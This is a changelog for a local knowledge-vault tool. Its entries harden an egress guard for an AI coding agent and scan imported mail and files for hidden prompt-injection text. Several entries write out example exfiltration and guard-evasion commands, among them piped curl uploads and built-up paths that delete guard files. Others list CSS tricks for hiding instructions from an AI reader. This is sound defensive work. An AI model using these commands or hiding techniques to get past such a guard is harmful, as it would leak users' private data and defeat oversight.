# Changelog

Versions here track `pyproject.toml`'s `[project].version`. Public releases
are tagged `v<semver>` (e.g. `v0.9.0`) per `docs/adr/0001-publish-via-clean-room-export.md`
(mechanism unchanged; naming refined by `docs/adr/0004-versioning-release.md`
Ruling 3, superseding the earlier opaque `v1, v2, ...` counter).

## [Unreleased]

## [0.31.0] — 2027-01-01
### Security
- **The guard now checks a file that a pipe hands to a command that sends data.** `cat notes.md | curl -d @- …` passed, although `curl -d @- … < notes.md` was refused. Both are now inspected for the terms of your vault. This covers the usual commands that print a file (`cat`, `grep`, `base64`, `tar` and others), also in a group or a loop. The guard also sees a sending command after `do`, `then`, `!` or a `case` pattern; before, it did not. The limits are in `docs/security-acceptances.md`, A-06, limit 2.
- **The report of `brain sync` and `brain rebuild` no longer names a file that an open level conflict hides.** The search already hid such a file from a reader with a limited level, but the report could still show its id and its path. Such a reader now sees only the number of files.
- **The guard sees a sending command behind `stdbuf`, `caffeinate`, `sudo`, `flock` and similar programs.** Before, it did not check such a command.
- **The guard reads a file named by a bundled or short option,** for example `curl -sT file`, `curl -sd@file`, `gh issue create -F file` or `wget --post-fi=file`.
- **The guard again reads a piped file when `grep` or `sed` hands it to a later command that can send it.**
- **The host jobs no longer write through a linked `.brain` folder, and no longer load a Python file from the current folder.**
- **A new vault now waits for your approval.** The hourly job only reports a setup request (`brain alerts` says so; `brain provision-drain` shows the command). You approve it with `brain provision-local <vault> --workspace <folder>`. Before, any folder next to a registered workspace was set up on its own.
### Fixed
- **The long-running server sees what another process added or rebuilt,** on search, dossier, get, grep and recent. Before, it could call an existing note only "probable" or miss a newer note until a restart.
- **The resident server keeps its `own_output` and `drift` marks** after it answers a question that needs a second look at the vault.
- **Two slow paths are fixed:** a note with thousands of spaces after `generated_by:`, and an email with many nested parts.
- **An email keeps a file that sits inside its formatted text.** A PDF inside the HTML side of a message was left out with no warning. The original `.eml` stays in `raw/originals/`: import it again to get the file.
- **`brain recent`, `get` and `grep` no longer wait behind a search.** The resident process now answers only the commands that load a model.
- **`brain status` reports a job that stopped running,** with the same rule as `brain doctor` (`escalated_branches`).
- **The hint about newer notes no longer counts retired notes.**
- **The quarantine counts of `doctor`, the monthly summary and the health history now use one rule.** Hidden files, reason files and resolved files are not counted.
- **`brain connect` reads the switch `BRAIN_MCP_SKILLS_DISABLED`,** the same name as the server.
- **The guard no longer counts a web address in a `grep` or `sed` pattern as a send.**
- **The guard gives the same answer each time.** It refused some harmless commands with `while read` loops as too long in about half of the runs.
- **A digitally signed email keeps its attachments.** The import put one empty file in their place and gave no warning. A forwarded email inside a signed email also keeps its text. Import an earlier signed email again to get its attachments.
- **The guard no longer refuses a command whose input is `/dev/null`.** That input is always empty, so nothing can leave the Mac with it. A real input file is inspected as before.

### Removed

- The unused graph search (`hybrid_search_graph`, `retrieval/multihop.py`) is removed. No command or server tool called it.

## [0.30.0] — 2026-12-31
### Security
- **`brain maintain` no longer names hidden notes to a reader with a limited level.** Such a reader now gets dates and counts, and no warning lines. A full reader and the hourly job see the same report as before.
- **The report of an import no longer names hidden files.** This is for `brain ingest`, `sync` and `check`. A reader with a limited level could read the name of a second format, a repaired deliverable, a hidden archive, a replaced note, a draft, a linked note, or the folder of a held file. Such a reader now sees only the parts of the report that have a check, and the report says which parts it leaves out. `brain snapshot` gives such a reader the number of changed notes, not their names.
- **A file with a copied id no longer takes the place of your note in the search.** Before, a file that somebody put into the vault with the id of a note replaced that note in the index. Now the note stays, and `brain sync` names the other file. A signed file still takes the place of a file that nobody signed.
- **On Python 3.10, Brainiac no longer imports pictures and PowerPoint files.** The newest image library for Python 3.10 has 44 known faults, and 5 are critical. These files go to `inbox/_quarantine/python_too_old_for_images/`, and a scanned PDF is not read. To import them, reinstall Brainiac with Python 3.11 or later, then move the files back to `inbox/`. Python 3.11 and later are not affected.
- **A picture in an Excel file is never opened, on every Python version.** Brainiac never used it, but the Excel library gave some of them to the image library.
- **`brain ingest-transcript` refuses a transcript that hides an instruction.** It now runs the same scan as the inbox and writes nothing.
- **A huge planted file can no longer fill the memory, and a planted pipe can no longer block `brain exceptions`.** Reads of the shared folder now have a default size limit: 64 Mi characters for text and 200 MB for other files.
- **The first secret file of a new vault now protects its near copies.** Brainiac compares each new file with the secret notes that it holds. When the vault had no such note at the start of a run, it skipped this check for the whole run. A changed copy of a secret file in the same run could then get the level `Internal`.
- **The graph search hides a note with a raised level also while the index is behind.** The import updates the index at once, so this closes a second line of protection that did nothing.
- **`brain supersede` no longer signs a note that you changed by hand.** Before, it signed your change with its own, and nobody had checked it. Now `supersede`, `unsupersede` and the deliverables folder stop, and nothing changes. The message says what to do: check the text, save it with `brain write`, then try again.
- **A hand change after a failed write is found again.** Before, a failed write made the audit check forget the note, so a later change did not show.
### Fixed
- **A reader who may see only some notes now gets a full list from `brain search`.** Before, hidden notes took places in the list first, and few or no results stayed. The reply still counts the hidden notes. It says so when that count is not complete, or when hidden notes can still take places.
- **A decision question of such a reader now also gets full lists.** Before, hidden notes took places in the decisions and sources of `brain dossier`. When decisions above the level exist, the reply now says so also beside a decision that it found.
- **`brain diagnose` now explains the list that this reader got.** Before, its ranks also counted hidden notes.
- After Brainiac raised the level of one note, each decision question said for ever that the index is old. It now says so only when a file changed.
- **`brain sync` now names a file that is not in the search because another file has its id.** It names both files and says what to change. `brain doctor` gives the number, and the vault check fails when two files declare one id. The file that was in the search first stays there.
- **The message about a refused change now names each file.** For an id that changed outside Brainiac, it no longer says "classification downgrade", and it says which text and which id the search holds.
- **An email no longer loses text without a message.** Four cases are repaired. When the plain text part is blank, Brainiac reads the HTML part, and the import report says so. The text of a forwarded email stays with that email. An email that is attached to an email is imported with its full text. Text after an `<embed>` element is kept (for an HTML file, this went wrong only when the main HTML reader failed).
- **An error in the middle of an email or a ZIP file no longer loses the other files inside it.** Before, Brainiac removed the outer file first, and later called the same file a duplicate. Now the file stays until all its members are done, the report names it, and the next run tries it again. If an earlier version lost members, put the same file into `inbox/` again: Brainiac now imports what is missing. Each file gets at least the level of the email or ZIP file that holds it.
- **An attachment is no longer lost when an import stops at the wrong moment.** Before, the next run called the email a duplicate and did not look inside. Two different emails with the same text had the same fault: a second attachment with the same name now goes to quarantine, and the report names it.
- **An email whose plain text holds only invisible characters is read from its HTML part.**
- **An Excel import says when a sheet does not record its width.** Columns after the first 200 are not read, as before.
- **One damaged file no longer stops every import.** This was the case for a damaged count of failed attempts, and for a damaged note of a file that waits for a decision on its level.
- **A file with a very long name is imported.** Before, a file with a name of more than about 170 characters failed three times and then went to quarantine. With about 250 characters it also stopped one run. The note gets a shorter id. A file that goes to quarantine or to the duplicates can get a shorter name there.
- **A new vault passes its own audit from the first day.** Before, setup signed the four sample notes before it made the signing key. `brain verify-audit` then said that the log could be missing, and later a tamper question came. A vault that has this fault keeps it until you run `brain init --full --apply` again.
- **Setup no longer says that it worked when the index build did not finish.** This was the case when the build took longer than 10 minutes or could not start.
- **A command that finds a damaged search index now names the repair.** Before, it showed only "file is not a database". The Chat tab and Cowork still show the old text.
- **An Excel import now says when a sheet is wider than 200 columns.** Brainiac reads the first 200, as before. The import report names the sheet.
- **An Excel file is imported also when one sheet holds only a diagram.** Before, the whole file went to quarantine. Now Brainiac reads the other sheets, and the import report names the sheet that it did not read.
- **You can now confirm or dismiss a level that Brainiac holds for you.** 0.29.1 said so, but no command did it. `brain inbox` now asks one question for each held file: keep the higher level, or go back to the earlier level. It does not offer the way back when the note has a higher level now, or when its file has no signature for its present text.
- **One answer about a file in quarantine no longer closes the question for later files.** Brainiac asks again when a new file goes there for the same reason.
- **The answer "discard it" for a file in quarantine now does something.** Before, it only closed the question. Now the next hourly run moves the files of that question to `inbox/_quarantine/_resolved/` and deletes nothing. Brainiac offers this answer only when it knows exactly which files the question is about. The monthly summary no longer counts resolved files.
- **The warning about a deliverable below the default level now has a known name.** Before, `brain alerts` showed it as not recognised.
- **One special line character in a query no longer stops `brain eval replay`.** Before, it refused the whole query log.
- **An exact-word search (`brain grep`) is faster.** It reads each note once, not line by line. The answers are the same. A search with `--regex` works as before.
- **A list of results looks for one private file once, not once for each result.** This file says which hand changes you accepted. Each answer still checks it again.
- **`brain diagnose` no longer confirms a hidden note after a conflict between two levels.** Until the next hourly sync, it named the note. Now a hidden note and a missing one get the same reply at once.
- **A search for an exact name no longer shows that a hidden note has the same name.** After a level conflict, the reply still gave a score and `probable` until the next sync. Now it says `unknown` and gives no score, at once.
- **Three other replies no longer name a note that a level conflict hides.** They are the old links on the morning page, the receipt of an import, and the list of duplicates after an import.
- **A note that a level conflict hides no longer takes a place in a `brain grep` list.** Until the next sync, the list came back one note short, so a reader could test the words of the hidden note.
- **The reply of an import no longer names the note whose level it raised.** The list of level conflicts, and the row of a refused deliverable, gave its name to a reader who may not see the note.
- **A hidden copy no longer takes the readable copy of a document out of a search.** After a level conflict, the two copies still counted as one until the next sync, and the reply could name the hidden copy.
- **The graph search shows your own notes again while a container file waits for a decision on its level.** It took each note for a raw source and raised its level, so a reader with a lower limit got none. A graph result now also names the path of the note.
- **A search for more than 128 results no longer stops with an error.** The meaning search looks at no more than the nearest 4,096 text pieces.
- **`brain diagnose` no longer stops with an error on a large vault.** For a note outside the nearest 4,096 text pieces, it says so.
- **A search for a name no longer stays wrong after one failed read of the index.** Before, a long-running Brainiac process kept the empty answer of the failed read and did not find that title until the next sync or restart. Now it reads again.
- **On Windows, a scheduled job whose program is missing now ends with the code 127.** The hourly job gave 70, which means another fault. The watch job gave 0, which means that all is well.
### Removed
- **Two internal tools and some code that nothing used.** No command changes.

## [0.29.1] — 2026-12-29
### Security
- **A repeated import handles the level of the first copy strictly (TRUST-01).** When you import a file again at a higher level, Brainiac holds the first copy at that level and says so. You can dismiss a level that only the file itself claims, but not a level that you named.
- **Brainiac reads the level setting of a host strictly.** Check its spelling when a session shows fewer notes than before.
- **More hidden text in a mail or a document is found.** Brainiac now reads the text the way a browser does, so a hidden instruction that you cannot see in the note goes into quarantine. This also covers the subject, the sender name and the name of an attachment. A note that quotes such an instruction in visible markup, as a code example, or behind an embedded drawing or video can now go into quarantine too. A command that is cut into hidden pieces is also found when other markup stands between them.
- **The injection scan now names a note that it could not read.** Before, `brain integrity --injection` left such a note out, so it looked clean. Now it counts it as `unreadable (not scanned)` at every cap, and the weekly run raises an alert with the count. The result lists the name and path only at a cap that may see the note: `MNPI` when its level cannot be read. The JSON output has a new key, `injection_unreadable`.
- **A slow server can no longer hold the updater, and a file named `pip.py` in the start folder no longer runs.** The whole answer of the release feed has one time limit. The updater starts `pip` from the root folder.
- **Known faults in two libraries are accepted until 2027-03-31.** They are the filelock and Pillow faults on Python 3.10, and one Pillow fault with no fix on every Python version. A-16 in `docs/security-acceptances.md` gives the reasons.
- **The Cowork start script ignores your `PYTHONPATH` (TRUST-02).** A Python file planted in the current folder or in the caller's `PYTHONPATH` no longer runs through it, and the installer no longer follows a link swapped in for `CLAUDE.md`. The installer now also leaves the current folder, because Python 3.10 ignores the setting that protects it.
- **The guard runs a command only when its check clearly allows it (GUARD-01).** Any other answer, or an exit without an answer, refuses the command. Four kinds of harmless command that it refused before now pass; A-06 in `docs/security-acceptances.md` names them.
- **A planted link in `.brain` can no longer send a draft outside the vault (TRUST-03).** The draft stops before anything is created.
- **The weekly summary files are readable only by you (TRUST-04).**
- **The guard stops three more `curl` and `wget` spellings that would replace its own files.** They took a hidden folder from the URL, took the home folder from a `curl` variable, or used `wget -4n H`. A-06 in `docs/security-acceptances.md` now names the `curl` forms that still get through.
- **The audit log names a first signature (TRUST-01).** When you accept a higher level for a note, or answer a question about a note, that never had a signature, the change is still made. The audit entry now says that this is the first signature and that no earlier version could be compared.
- **Brainiac no longer signs a note that you changed by hand (TRUST-01).** Before, your answer to a question about such a note also signed your change, which nobody had checked. Now an answer, an accepted raise and an automatic repair all stop, and nothing changes. The question stays open and the message says what to do: check the text, save it with `brain write`, then try again.
- **The same stop applies when an earlier write of the note failed (TRUST-01).** Before, a failed write made Brainiac forget the last signature, so it could sign changed or older text. Now only the newest signed text counts. A retry of the same write still works.
- **An interview record is at least `Internal` (TRUST-01).** Before, the record of answers about `Public` notes was `Public`, with your own words in it.

### Fixed
- **A bad character in the file path of one note no longer stops an import.** The import reports that note and goes on.
- **A huge file in place of the published Cowork copy can no longer hold up the hourly job.** Brainiac stops the read at the size in the signed record, also when the file is swapped during the check.
- **A huge manifest file in the shared Cowork folder no longer fills the memory of the computer.** Brainiac refuses a manifest of more than about one million characters and writes a new copy.
- **The access limit `BRAIN_MAX_EGRESS_TIER` accepts any letter case.** Before, `public` gave the wider level `Internal`.
- **A pipe, a link or a very large version file in the shared Cowork folder no longer stops `brain alerts`.** It reports such a file as an unrecognised version.
- **The Cowork health check no longer calls a normal copy stale (SPEED-03).** `vm-doctor` now says that a copy can be about 13 hours old when nothing changed, and that it is stale after 24 hours.
- **In Cowork, a decision question now says when the copy is older than 24 hours (SPEED-01).** The answer stays the same, with a warning that the host computer must be on; a short answer keeps a short warning. Before, the check looked for a file name that the host never writes, so the warning never appeared.
- **The workspace sweep no longer overwrites a file that arrives in the inbox at the same moment.** The sweep now takes the free name first, so the other file gets another name.
- **The updater goes on after a crash at a bad moment.** A crash while an update was rolled back, or while a new trust root was saved, no longer stops all later updates.
- **A lost import record is repaired from a private copy (DATA-01).** Details are in the next point.
- **Import names and limits no longer mix up files (DATA-02).** A folder named `2026` or `null` keeps its project, two files with one name on one day keep separate recovery entries, an interrupted archive counts each file once, and a help text now gives the steps in a safe order.
- **The alert program and the care script agree on when the hourly job stopped (SPEED-02).** Both count from the end of the last good run.
- **A fault found by `brain doctor` during an hourly check is no longer hidden (SPEED-03).** The next report runs the full check again.
- **A damaged import record no longer lowers the level of a known file (DATA-01).** Brainiac now keeps a private copy of the record that connects each imported file to its note. When the shared record is missing, damaged, a link or not readable, a file you drop again is still known, and the next import repairs the shared record. Without a private copy, for example on a new Mac, Brainiac makes the record again from the signed notes and tells you once how many files have no link. When an entry is still missing (also after a rebuild or with a complete record), Brainiac compares each unknown file with `raw/originals/` and imports an identical file at `MNPI`, saying why in its drop-zone warning and signed log entry (transcripts record it in the signed log entry); unrelated files keep their usual level. When an entry under `raw/originals/` cannot be compared, a link, special file or unlistable folder gives every new file `MNPI` and an unreadable regular file gives same-size new files `MNPI`; while the record is not waiting, Brainiac raises an `import-record-blocked` alert with the count and one safe owner step (while waiting, the waiting alert is shown instead). When the rebuild cannot see all the notes, originals or the audit log, it waits and tells you what to restore; until then, a file that can be a known one is imported at `MNPI`, never lower than before. Limits left: a kept original that was removed or changed, a re-saved copy with other bytes, an archive entry that cannot be judged (or an unreadable same-size original) raising unrelated files, and one archive walk per new file. No import writes over a record that it could not read or did not merge completely: the old file is kept. The signed log now also names the hash of each archived original, so a replaced file is not taken for the original. For a file that an older release imported, A-21 in `docs/security-acceptances.md` says what can and cannot be proved.
- **A note names its interview record only when that record exists (TRUST-01).** When the record cannot be saved, the note says that the details are kept apart. Brainiac adds the name after a later run saves the record, and tries again when the note cannot be changed.

### Changed
- **A decision question answers faster (SPEED-01).** The index freshness check keeps file hashes between commands.
- **A Cowork copy can be 12 hours old (SPEED-03).** The hourly job no longer writes a new copy when nothing changed.
- **The alert and the "what needs you" page keep notices apart from decisions.** When nothing waits for you, they say "3 notices, no decision waiting" instead of "3 things need you". When both exist, they give both counts.

### Removed
- **Unused code and the `BRAIN_SPEND_PRICING_FILE` setting are gone (CLEAN-01).** A tier conflict or a backup record that cannot be synced to disk now raises an error.
- **The compiled Linux program for Cowork is gone.** It needed a newer Linux library than the Cowork machine has, so it could not start there; the normal engine runs with Python. The workspace download is about 157 MB smaller, and `brain update` deletes the old files. The session setup script no longer replaces the working `brain` command with that program.

## [0.28.3] — 2026-12-27
### Security
- **The egress guard's own files are protected under the usual ways to spell their path (SEC-01).** A shell command could delete or replace the guard's hook script, engine pin or workspace registry by writing the path with `~`, `$HOME`, a variable, a glob or a relative path after `cd`, or in different letter case on macOS and Windows. The guard now resolves each word of a Bash or PowerShell command first, and refuses a change to a directory that holds those files, also when `find -exec` or `xargs` hands over the path, when the command is text for another shell (`echo '…' | sh`) or the path is a default inside `${X:-…}`. A project's own `.claude` behind an unknown variable (`rm -rf $WT/.claude`) still works. Running or changing another hook in `~/.claude/hooks` by its `~` name still works, and so does a cleanup that cannot reach the guard's files (`find ~/.claude -name '*.pyc' -delete`, `git clean -n`). What still gets through is listed in `docs/security-acceptances.md`, limit 4.
- **The guard no longer looks for `brain` on the inherited `PATH`.** Project settings can define `PATH`, so a repository could make the guard run a forged engine. A host with no engine pin and no engine in the managed venv, `~/.local/bin`, `/usr/local/bin`, `/opt/homebrew/bin` or `/usr/bin` now has no guard engine: run `brain install-hook` to write the pin.
- **Links and FIFOs planted at the generated pages, the health and intervention logs or the duplicate folder can no longer redirect or hang maintenance (SEC-03).** A compromised Cowork VM could make the hourly run overwrite, extend or delete a host file through a link at `backlinks.md`, `catalog.md`, a health log or `inbox/_duplicate`, or stop it with a FIFO. The hourly run now skips a FIFO at any note or state file it reads in the vault. It and `tools/validate.py --backlinks --catalogs` replace a planted page, and refuse a linked folder and report it. Three effects to know: a linked `.brain` folder stops health logging, a note linked from outside the vault is left out of the pages the hourly run writes, and a health-log lock that stays held fails after 60 seconds. Known limits, not fixed here: with a linked `.brain` folder, health-log rotation, its lock file and the archive clean-up still act in the linked folder; a `maintain.lock` with forged or damaged content still makes the hourly run skip, as if another run were active; and code that appends to a vault's own care-event log (`care-events.jsonl`), which the hourly run does not do, still follows a link and can hang on a FIFO.
- **A restore refuses a signed history when it cannot load the signing key (SEC-02).** Before, it restored the history without the check. A person who lost that key cannot restore such a backup.
- **An interview answer keeps the secrecy level of the notes it is about (SEC-04).** Text that quotes a restricted note could be saved at a lower level. An unclear link now gives the strictest level.
- **A forged or blocking schedule file can no longer hide a stopped maintenance job (SEC-05).**
- **The Windows setup refuses a folder name that could run as a command (SEC-06).**
- **A deliverable whose import fails keeps its level and its project (SEC-07).** After an error or a stopped run, a file from `inbox/_deliverables/` went to the ordinary inbox, and the next run signed it as `Internal`, although it was `MNPI`. Now it waits in a machine-owned folder under `inbox/_processing/`, and the next run tries it again at the same level and project. The same holds for a file taken in by the absorb driver and for a new try of a deliverable that is a scan without text.
- **A deliverable that cannot be imported is kept in `inbox/_held/`, and nothing retries it by itself (SEC-07).** The automatic quarantine retry no longer covers it. The run report, its receipt and the `.reason.txt` beside it name the place; fix the cause and drop the file again into its folder in `inbox/_deliverables/`.
- **Each file inside a deliverable's archive is now a deliverable too (SEC-07).** It gets its own anchor note with the level and project of the archive, so it also shows on the shelf. Before, it had only a source note, without a project.
- **A file from inside a deliverable's archive whose import is interrupted is kept in `inbox/_held/` (SEC-07).** It is not tried again on its own, because that would reset the archive limits. Drop the same archive again: that imports all its files.
- **Before a rollback to an older version, move the files out of `inbox/_held/` and `inbox/_processing/_deliverables/`, and keep them.** The older version does not read these folders. After the next update, drop them again into their folder in `inbox/_deliverables/`.
- **A new try of a scan without text is never signed below the level of its first note, or below a higher level that an open conflict gives that note (SEC-07).** The new note was `Internal`, also when the first note was higher. An ordinary scan stays an ordinary file. When the ingest record does not name these bytes for a first note above `Internal`, the nightly retry skips that scan and says why.
- **The nightly retry no longer overwrites a file that waits in `inbox/` under the same name (SEC-07).** It takes another name, and a half-written copy is never taken in.
- **Deliverables that an older version already left in `inbox/`, `inbox/_processing/` or `inbox/_quarantine/` do not get their level and project back (SEC-07).** The next runs take in the files in the first two folders as `Internal`, and the nightly retry can still import some of the quarantined files as `Internal`. Move them out, and drop them again into their folder in `inbox/_deliverables/`. A `.supersedes` file beside a drop is still not applied when the first import of that drop fails.
- **A path built in parts with `+=` can no longer reach the egress guard's own files (SEC-01).** The guard read each assignment alone, so `p=/dir; p+=/registry; rm "$p"` passed. It now joins the parts, and refuses a command with too many or too long parts.
- **A padded command can no longer outlast the egress guard.** A very long command could pass the guard's 15-second limit. The guard now refuses it before that limit.
- **Python code that lies in the folder of a session no longer runs.** The alerts hook started Python in that folder, so a `json.py` in a downloaded project ran as the user at each session start. The alerts hook, the session-start hook and each `brain` process that the engine starts now ignore that folder.
- **A crash of the egress guard now refuses the call on Windows too.** On Windows the guard runs without its launcher script, so an error in the guard let the command through without a check. macOS and Linux already refused it. A loop such as `for '*' in a`, which would cause such an error, is now read correctly on all systems.
- **The guard now stops the common `curl` and `wget` commands that would replace its own files.** It reads their output, log, header and cookie file options, and the name that they take from the URL. Ordinary downloads work as before. Some unusual spellings still get through; `docs/security-acceptances.md` (A-06) describes the limits of this protection.
- **An accepted raise no longer signs a note that somebody changed after its last signature.** The answer is refused with the reason, and the question stays open. A change that the owner ruled on is still accepted.
- **One bad byte from a Cowork VM no longer stops the alerts.** A damaged version file is reported as an unknown version, and a damaged exceptions summary counts as no summary.

### Fixed
- **A damaged record of unfinished deliverables is now reported instead of ignored (REF-03).** When a file dropped in `inbox/_deliverables/` was interrupted, the only note of the missing anchor sat in a host-private file. A damaged file read as "nothing pending" and the next drop overwrote it. Now the file stays, `brain ingest --json` and `brain sync --json` name it under `skipped` (plain text output shows only a count), and new deliverables wait in their folder until it is repaired. Other inbox files are still taken in. The file now has a version and a checksum. Each write is also synced to disk where the filesystem allows it; where it does not, and on Windows, a power loss can still lose the last change. If the disk reports an error while the file itself is synced, the new record is still used and the dropped file goes in. The record before it stays next to it as `<name>.kept`, except on a filesystem without hard links, and the log names both files. The next write that syncs removes the copy. An error while the folder is synced is not reported. A file from an earlier version is still read. The supersession and batch records use the same code and their files did not change.
- **An interview answer is kept and retried when its record cannot be written**, with its own date and its strictest level.
- **Claude Desktop now gets the same warnings as the command line (REF-02).** A `search` through `brain-mcp` says when the semantic model is not applied yet (`embedder_notice`), and a `dossier` says when the vault holds newer notes than its answer (`freshness`). Both surfaces now build these replies with the same code. A compact dossier stays below its byte limit with these fields in it, and the limit no longer changes what they say.
- **`brain dossier --compact --json` stays within its documented 32,768 bytes.** It was measured without indentation but printed with it, so it could be much larger. It now prints one line; the JSON content is the same. When background care has stopped, its warning is now also in the reply's `safety_warnings`, as on MCP.
- **The freshness count leaves out notes that an open secrecy conflict withholds.** Before, the count and the newest date could include them.
- **Oversize staged files no longer crash the ingest drain.** A received file over the size cap is quarantined, and only its own receipt is updated.
- **The leak check of a large Cowork folder now finishes.** `brain doctor` gave it
  20 seconds; a clean folder of 19,250 files needs 48. The limit is now 120, and
  `BRAIN_MOUNT_SCAN_BUDGET` still changes it.
- **An update no longer points the Claude Code hooks at a temporary Python environment.** The cleanup of that folder could make the egress guard refuse every command. `brain update` now uses `~/.brainiac/venv` when it works. It also recognises a guard registered with the timing wrapper, so its hook refresh is no longer skipped.
- **Setup no longer adds a second Claude Desktop server for a vault that already has one under another name.** Existing duplicates stay; remove them in the Claude Desktop settings.
- **The Cowork installer no longer rebuilds the index when another Brainiac run only holds the writer lock.** It stops and asks you to run it again.
- **A repaired background job no longer skips its first run** because an older run ended after the repair began.
- **The guard's refusal of a file path that it cannot resolve now says how to rewrite the command.**

### Changed
- **A search with several `--variant` phrasings ranks its results once instead of once per phrasing.** In our test with three phrasings, the median time went from 16.3 to 9.9 seconds, and the ranking scores on 38 test questions did not change.
- **The nightly check for the same text at different secrecy levels is faster**, at least 8 times on 2,000 test notes, and finds the same pairs.

## [0.28.2] — 2026-12-23
### Security
- **The PDF library is updated: pypdf 7.4.0, and at least 7.2.0 is required.**
  CVE-2026-150312: a crafted PDF could make 6.21.4 use a large amount of memory.
  Checked on 864 real PDFs: the same words, the same scan result for each file,
  and fewer words split or joined by mistake.
### Fixed
- Two tests no longer fail for reasons outside the code: one reused a compiled
  file from the same second, and one inherited a variable from the merge hook.

## [0.28.1] — 2026-12-22
### Security
- **Hidden text that names a web or email address is now blocked at ingest.** A
  politely worded hidden request matched no command pattern, so it was only
  labelled. The same rule now covers a sentence with an address in an HTML
  comment. Checked on 1,675 real originals and 8,585 notes: none newly blocked.
- **Four more ways to hide text on a page are seen**, in both HTML parsers and in
  HTML inside a note: `-webkit-text-fill-color`, `var()`, `color-mix()` and
  `filter:opacity()`. A colour the scan cannot read (`oklch()`, an undefined
  variable) makes the note read `incomplete`, never `clean`.
- **A malformed number in a style no longer hides text from the scan.**
  `color:rgb(1.2.3,0,0);display:none` made the scan drop the whole style of that
  element, `display:none` included.
- **Text whose style the scan cannot read now fails closed.** It is labelled as
  possibly hidden, and blocked when it holds a command or an address. Before, it
  passed with an `incomplete` mark.
- **Excel files are scanned for hidden text**: white or tiny text, the `;;;`
  number format and hidden sheets. A hidden sheet of ordinary data is labelled
  and admitted. Hidden rows and columns are not seen yet.
### Fixed
- **The weekly synthesis runs again.** It refused the tool the Claude CLI uses to
  deliver a structured answer, so every run failed. Every other tool still
  refuses.
- **An update no longer skips the new version's first hourly run.** An old run
  that finished just after the update counted as the new version's own.
- **Undoing an update no longer leaves the hourly job unloaded.** On a busy Mac
  the job was loaded before launchd had stopped the old one; the load now retries
  for up to 5 seconds.
- The release check no longer rejects a package built at an odd second: ZIP times
  have a two-second step, and both sides now round the same way.
- The security overview and the authorization memo said that reads are not
  logged. They are, since 0.20.31, and both pages now say what the record holds.

## [0.28.0] — 2026-12-22
### Added
- **Opt-in change-scoped test selector for `make check`.** Added `tools/select_tests.py` and an opt-in selection flag on `tools/run_check.py` (used by `make check`; `make check-full` and the merge gate keep the default full suite). Falls back to the full run on unknown, deleted, renamed, or config changes or selections above 50%.
- **Pinned installer downloads with SHA-256 verification.** Added `tools/package_installer_pins.py` (wired into `tools/package_clients.py`) to stamp and validate a release tag and SHA-256 digests for `install.sh` and `install.ps1` across all install docs and skill mirrors.
- **Explicit `--acceptance-waiver` release flag.** Added `--acceptance-waiver` to `tools/publish_public.py` for owner-waived routine releases.

### Changed
- **Relocated vault layout as the single default.** Updated `brainiac-install` and `brainiac-cowork-setup` (and all generated mirrors) to prescribe placing the vault outside the attached Cowork workspace folder (VULN-3385), removing the conflicting sandbox `provision-request` path.
- **Unified capture skills and `save-conversation` filter.** Aligned `vault-ingestion`, `promote`, and `save-conversation` on VM `draft-capture` only (host-only `--publish` and signing), guarded against filename collisions, and repaired the `save-conversation` filter syntax.
- **Dependency upper bounds below next major.** Capped `pypdf>=6.21.4,<7`, `huggingface-hub>=0.20,<2`, and `cryptography>=49,<51` in `pyproject.toml` and `uv.lock` with no third-party version changes.
- **Removed dead doc references and `_STALE` blanket allowlist.** Cleaned up stale references in `docs/` and skills, and tightened `tests/test_docs_cited_paths_exist.py`.

### Fixed
- **Missing or blank index reports `index_not_built`.** Read commands on a vault with no built index now return `index_not_built` with `next_step: brain sync` (exit 3) without creating an index file, instead of raising a raw `OperationalError` or returning an empty list.
- **Fail-closed health reporting and missing-`jq` fallback.** `brainiac-health`'s `health_report.py` now reports `VERDICT: BROKEN` (exit 2) on crashes, blank output, invalid UTF-8, JSON error payloads, empty `{}` rows, and exit 2+ while preserving `DEGRADED` for valid actionable exit-1 `brain doctor` findings; `session-start.sh` prints a fallback line when `jq` is absent.
- **Branch-switch and recursive-scan command guards.** Closed bypass forms in `.claude/hooks/block-main-checkout-branch-switch.py` and `.claude/hooks/block-vault-recursive-scan.py` while keeping quoted commit-message text and stated controls unchanged.
- **Merge-gate status truth and load-failure triage.** Added direct-commit recording, `commits_after_tested` tracking, and focused rerun classification (`failed_load` vs `failed`) in `tools/merge_gate.py` and `.claude/hooks/session-start.sh`.
- **`brainiac-uninstall` parity with install.** Expanded uninstall coverage across all 3 mirrors to handle the weekly synthesis job, optional care job, `SessionStart` hook, and Windows registry entry.
- **CI type diagnostics and post-verify wheel check.** Reduced `src/brain` type diagnostics below 19 and aligned the post-verify wheel envelope check.

## [0.27.0] — 2026-12-20
### Added
- **MCP SDK 2.3.0 upgrade and host-selected tool profiles.** Upgraded the MCP SDK dependency to `mcp==2.3.0` with dual-era compatibility, added structured tool-catalog descriptions with host-enforced profiles, structured outputs and response sanitization, and automatic tool/skill refresh across engine releases.
- **Local intake staging, receipt store, and `receipt_status`.** Added local intake staging and claim (`brain ingest`), a durable receipt store with quarantine handling, and the read-only `receipt_status` MCP tool.
- **Compact decision summaries, version compare, and evidence view.** Added compact decision summaries and version-comparison retrieval, the self-contained MCP evidence view (`evidence-view.v1.html`) with stale-reply and host display-cap guards, and opt-in bounded version clarification.
- **Opt-in review-queue event subscriptions and skill pointers.** Added opt-in MCP review-queue event subscriptions, wired skill pointers across `brain connect` and `AGENTS.md`, and verified packaged cross-client journeys across Claude, Codex, and Cowork.
- **Stabilization milestone (carried forward from `0.25.8`, which was not included in `0.26.1`).** Includes automatic corrupt-index self-repair with activation journaling, decision-layer source retention, snapshot drift withholding, fail-closed inbox answer durability, `tokenizers>=0.15,<1.0` compatibility pin, and Cowork `CLAUDE.md` symlink refusal.

### Fixed
- **MCP, task, and sandbox hardening.** Checked `CompactDossierTooLarge` before `ValueError` in the MCP error map, preserved unreadable/malformed task records with audited rejections, used random request state IDs in the transfer sandbox, added `inputSchema` and fail-closed empty-scope/tier checks in the remote sandbox, and blocked `read_only` to `guide_only` downgrades while pruning before building `skills-manifest.json`.
- **Packaging, cleanroom export, and CI parity.** Preserved cleanroom `dependency-manifest.json` in `sync_engine_assets`, allowed `build_skills_manifest` on registered checkouts, verified canonical wheel content/timestamps/EOCD bounds across OS zlib implementations, restricted `uv.lock` environments to CPython, reduced `src/brain` type diagnostics below the ceiling, and documented Linux ELF preflight in `brainiac-update`.

## [0.26.1] — 2026-12-19
### Fixed
- Pinned `[build-system] requires = ["setuptools==80.9.0"]` to match `pypi-publish.yml` so local and CI wheel builds produce byte-identical archives for pilot-approval digest verification.

## [0.26.0] — 2026-12-19
### Added
